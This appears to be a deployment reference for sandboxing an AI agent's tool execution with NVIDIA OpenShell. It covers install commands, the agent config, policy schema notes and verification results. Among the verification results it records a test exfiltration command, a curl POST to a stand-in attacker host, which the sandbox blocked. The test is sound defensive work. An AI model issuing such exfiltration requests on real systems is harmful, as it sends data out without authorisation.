# NVIDIA OpenShell Setup (reference from the original InstaBox deployment, 2026-12-18)

> The setup wizard now generates `openshell/policy.yaml` for your own sources/models/SMTP and
> `openclaw.models.json` for your chosen model chain; `./setup.sh --deploy instabox` renders the
> config below with your VM's actual user, paths, and generated policy. Use this page as background.

OpenClaw routes agent tool execution (`exec`, file tools) through the OpenShell sandbox
backend plugin `@openclaw/openshell-sandbox` with the default-deny policy in
`openshell/policy.yaml`.

## Versions used

- OpenShell CLI + local gateway **v0.1.12** (Debian package; v0.1.13 no longer publishes `.deb`,
  so install with `OPENSHELL_VERSION=v0.1.12`).
- OpenClaw **2026.12.15** on Debian 13 (InstaBox `agent-browser` template), Docker Engine 29.8.
- `@openclaw/openshell-sandbox` plugin 2026.12.14.

## Steps performed on the VM

1. **Enable linger + install OpenShell v0.1.12** (runs a local Docker-backed gateway as a
   systemd *user* service at `https://127.0.0.1:17670`):

   ```bash
   sudo loginctl enable-linger "$APP_USER"   # deploy script uses the VM user (e.g. dev)
   export XDG_RUNTIME_DIR=/run/user/$(id -u)
   export DBUS_SESSION_BUS_ADDRESS=unix:path=$XDG_RUNTIME_DIR/bus
   curl -LsSf https://raw.githubusercontent.com/NVIDIA/OpenShell/main/install.sh \
     | OPENSHELL_VERSION=v0.1.12 sh
   openshell status            # Status: Connected, Authentication: Authenticated (mTLS)
   ```

2. **Build the workload image** (OpenShell's default `--from openclaw` alias is not a Docker
   image; the sandbox needs a real workload image with python3 + CLI deps):

   ```bash
   docker build -t toydrive-sandbox:latest -f openshell/Dockerfile.sandbox openshell
   ```

3. **Install the OpenClaw OpenShell plugin:**

   ```bash
   openclaw plugins install @openclaw/openshell-sandbox
   ```

4. **Prepare the agent workspace** (`~/.openclaw/workspace` on the VM, mirrored into `/sandbox`
   in the sandbox): the `toydrive` skill files, `config/`, `db/schema.sql`, `tests/fixtures/`,
   and `data/` (SQLite DB + `.ics` output) live there. The host `toydrive-web.service` reads the
   same `~/.openclaw/workspace/data/toydrive.db`. `.env` stays on the host outside the workspace
   and is never synced into the sandbox.

5. **Configure OpenClaw** (validated with `openclaw config validate`):

   ```json
   {
     "agents": {
       "defaults": {
         "sandbox": {
           "mode": "all",
           "backend": "openshell",
           "scope": "session",
           "workspaceAccess": "rw",
           "docker": {
             "env": {
               "TOYDRIVE_DB_PATH": "/sandbox/data/toydrive.db",
               "TOYDRIVE_ICS_DIR": "/sandbox/data/ics",
               "TOYDRIVE_TRUST_PROXY_DNS": "1",
               "BOARD_PIN": "1225",
               "PUBLIC_BOARD_URL": "<published https url>",
               "ENABLE_SCALEDOWN": "true",
               "SCALEDOWN_API_KEY": "...",
               "SCALEDOWN_API_URL": "https://api.scaledown.ai/v1/compress",
               "SMTP_HOST": "smtp-relay.brevo.com",
               "SMTP_PORT": "2525",
               "SMTP_USERNAME": "...",
               "SMTP_PASSWORD": "...",
               "SMTP_FROM_EMAIL": "...",
               "SMTP_FROM_NAME": "ToyDrive Dispatch (Test Mode)",
               "TEST_RECIPIENT_EMAIL": "..."
             }
           }
         }
       }
     },
     "plugins": {
       "entries": {
         "openshell": {
           "enabled": true,
           "config": {
             "from": "toydrive-sandbox:latest",
             "mode": "mirror",
             "policy": "/data/home/toydrive-dispatch/openshell/policy.yaml"
           }
         }
       }
     }
   }
   ```

   Notes:
   - `mode: mirror` syncs the local agent workspace into `/sandbox` before each exec and syncs
     changes (SQLite DB, `.ics` files) back to the host so the Mobile Needs Board sees them.
   - `TOYDRIVE_TRUST_PROXY_DNS=1` tells `fetcher.py` to accept OpenShell's synthetic policy-DNS
     addresses (`198.18.0.0/15`) inside the sandbox; literal private/loopback IPs, localhost, and
     registry hosts are still rejected, and OpenShell enforces the real destination allowlist.
   - SMTP/ScaleDown credentials are passed to the sandbox via `sandbox.docker.env` because
     OpenShell credential providers cover HTTP endpoints, not raw SMTP; egress remains restricted
     to the single allowlisted SMTP host. Inference keys stay on the host Gateway only.

6. **Policy schema:** the starter policy template used an older/placeholder schema
   (`default_action`, `network.allow`), which OpenShell v0.1.12 rejects. `openshell/policy.yaml`
   now uses schema `version: 1` (`filesystem_policy`, `landlock`, `network_policies` with
   `endpoints`/`binaries`, REST `access: read-only` for nonprofit sources, and `tls: skip` for
   the SMTP endpoint since SMTP sends the banner first and does STARTTLS in-session).
   Port `2525` is used for Brevo because outbound `587` from the InstaBox VM is refused.

7. **Restart & verify:**

   ```bash
   sudo systemctl restart openclaw-gateway.service
   openclaw plugins inspect openshell --runtime --json
   openclaw sandbox explain
   openshell sandbox list
   ```

## Verified behavior (2026-12-18)

- Agent `exec` runs inside OpenShell sandbox `oc-…` (`runtime: sandboxed`, workdir `/sandbox`).
- `fetch --source-id cityteam-sj` inside sandbox → `200`, cleaned page returned (allowed GET).
- `curl -X POST https://exfil.example.invalid/collect` inside sandbox → connection blocked
  (OpenShell `NET:FAIL`); `prompt_injection_detected` and `openshell_egress_blocked` events were
  logged via the CLI and appear on the Security Log tab.
- `send-draft --draft-id 1 --confirm` inside sandbox → real Brevo SMTP delivery to the hard-coded
  `TEST_RECIPIENT_EMAIL` only, outbox row synced back to the host DB and visible in Test Outbox.
